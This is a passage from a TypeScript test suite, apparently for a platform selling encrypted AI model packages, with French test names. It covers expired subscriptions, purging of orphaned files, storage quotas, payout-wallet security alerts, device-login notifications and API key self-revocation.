    const plan = await upsertPlan(user.id, product.id, null, { name: "Mensuel", kind: "SUBSCRIPTION", currency: "USDC", price: "2", interval: "MONTH" });

    const buyer = await makeUser();
    const ended = new Date(Date.now() - 2 * 86_400_000);
    const sub = await db.subscription.create({ data: { userId: buyer.id, productId: product.id, planId: plan.id, status: "EXPIRED", provider: "SOLANA", currentPeriodStart: new Date(Date.now() - 32 * 86_400_000), currentPeriodEnd: ended } });
    await db.entitlement.create({ data: { userId: buyer.id, productId: product.id, planId: plan.id, source: "SUBSCRIPTION", subscriptionId: sub.id, endsAt: ended } });

    const lib = await getLibrary(buyer.id);
    expect(lib.items[0]!.access).toMatchObject({ expired: true, renew: { planId: plan.id, subscriptionId: sub.id } });
    const device = await registerDevice(buyer.id, { name: "PC", publicKey: generateDeviceKeyPair().publicKey });
    await expect(issueKey(buyer.id, device.id, pkg.id)).rejects.toSatisfy(pkgError("no_access"));

    await db.entitlement.updateMany({ where: { subscriptionId: sub.id }, data: { endsAt: new Date(Date.now() - 90 * 86_400_000) } });
    expect((await getLibrary(buyer.id)).items).toHaveLength(0);
  });
});

describe("fichiers orphelins", () => {
  it("le worker supprime les fichiers sans paquet, anciens d'un jour, et garde les autres", async () => {
    const { utimes, mkdir: mk, writeFile: wf, stat: st, mkdtemp: mkt } = await import("node:fs/promises");
    const { purgeOrphanPackageFiles } = await import("@/server/packages/packages");
    const { packageDir, storagePath } = await import("@/server/packages/common");
    const previousDir = process.env.PACKAGE_DIR;
    process.env.PACKAGE_DIR = await mkt(path.join(os.tmpdir(), "aim-orphans-"));
    const { user, product } = await localProduct();
    const m = await makeModel("keep.gguf");
    const pkg = await createPackageVersion(user.id, product.id, { version: "1.0.0", runtime: "LLAMA_CPP", contentKey: m.key.toString("base64url"), files: [fileDecl(m)] });
    await uploadAll(user.id, pkg, m.encrypted);
    const kept = storagePath((await db.packageFile.findUniqueOrThrow({ where: { id: pkg.files[0]!.id } })).storageKey!);
    await mk(packageDir(), { recursive: true });
    const orphanOld = storagePath("orphelinorphelin01.aimenc");
    const orphanNew = storagePath("orphelinorphelin02.aimenc");
    await wf(orphanOld, "x");
    await wf(orphanNew, "x");
    const old = new Date(Date.now() - 2 * 86_400_000);
    await utimes(orphanOld, old, old);
    await utimes(kept, old, old);
    expect(await purgeOrphanPackageFiles()).toBe(1);
    await expect(st(orphanOld)).rejects.toThrow();
    await expect(st(orphanNew)).resolves.toBeTruthy();
    await expect(st(kept)).resolves.toBeTruthy();
    await rm(process.env.PACKAGE_DIR!, { recursive: true, force: true });
    process.env.PACKAGE_DIR = previousDir;
  });
});

describe("durcissement", () => {
  it("quota de stockage du créateur : refusé avant tout envoi", async () => {
    const { encryptedSizeOf } = await import("@/lib/packages/format");
    const { user, product } = await localProduct();
    const admin = await makeUser({ roles: ["USER", "SUPER_ADMIN"] });
    await setSetting("storage.creator_quota_gb", 1, admin.id);
    const size = 2n * 1024n ** 3n;
    const big = { path: "model.gguf", role: "MODEL", size: size.toString(), encryptedSize: encryptedSizeOf(size, 4 * 1024 * 1024).toString(), chunkSize: 4 * 1024 * 1024, sha256Plain: "a".repeat(64), sha256Encrypted: "b".repeat(64), hosting: "PLATFORM" };
    await expect(createPackageVersion(user.id, product.id, { version: "1.0.0", runtime: "LLAMA_CPP", contentKey: newContentKey().toString("base64url"), files: [big] })).rejects.toSatisfy(pkgError("storage_quota_exceeded"));
    await expect(createPackageVersion(user.id, product.id, { version: "1.0.0", runtime: "LLAMA_CPP", contentKey: newContentKey().toString("base64url"), files: [{ ...big, hosting: "EXTERNAL", url: "https://example.com/model.gguf.aimenc" }] })).resolves.toBeTruthy();
  });
});

describe("wallet de réception et alertes de sécurité", () => {
  it("le wallet de réception doit être lié au compte ; chaque changement est signalé", async () => {
    const { updateCreatorProfile } = await import("@/server/studio/studio");
    const { makeWallet } = await import("./factory");
    const { user } = await makeCreator();
    const stranger = makeWallet().address;
    await expect(updateCreatorProfile(user.id, { payoutWallet: stranger })).rejects.toSatisfy((e) => e instanceof StudioError && e.details?.payoutWallet === "wallet_not_linked");
    const mine = makeWallet().address;
    await db.walletLink.create({ data: { userId: user.id, address: mine, verifiedAt: new Date() } });
    await updateCreatorProfile(user.id, { payoutWallet: mine });
    expect((await db.creatorProfile.findUniqueOrThrow({ where: { userId: user.id } })).payoutWallet).toBe(mine);
    const mails = await db.emailMessage.findMany({ where: { to: user.email! } });
    expect(mails.some((m) => m.subject.includes("alerte de sécurité") && m.body?.includes(mine))).toBe(true);
    expect(await db.auditLog.count({ where: { action: "security.payout_wallet_changed", actorId: user.id } })).toBe(1);
  });

  it("autoriser un appareil est signalé, avec l'adresse IP tronquée de la demande", async () => {
    const { startDeviceLogin, decideDeviceLogin } = await import("@/server/developers/device");
    const user = await makeUser();
    const start = await startDeviceLogin("ip-x", "Portable", "203.0.113.x");
    expect((await db.cliDeviceRequest.findFirstOrThrow({ where: { userCode: start.userCode } })).requestIp).toBe("203.0.113.x");
    await decideDeviceLogin(user.id, start.userCode, true);
    const mail = await db.emailMessage.findFirst({ where: { to: user.email! } });
    expect(mail?.body).toContain("203.0.113.x");
    expect(await db.emailMessage.count({ where: { to: user.email! } })).toBe(1);
  });

  it("une clé API se révoque elle-même", async () => {
    const { createApiKey, authenticateApiKey } = await import("@/server/developers/api-keys");
    const route = await import("@/app/api/v1/me/api-key/revoke/route");
    const user = await makeUser();
    const { key } = await createApiKey(user.id, { name: "cli", scopes: ["run"] }, { notify: false });
    const res = await route.POST(new NextRequest("http://localhost:3000/api/v1/me/api-key/revoke", { method: "POST", headers: { authorization: `Bearer ${key}` } }), { params: Promise.resolve({}) });
    expect(res.status).toBe(200);
    expect(await authenticateApiKey(`Bearer ${key}`)).toBeNull();
  });
});
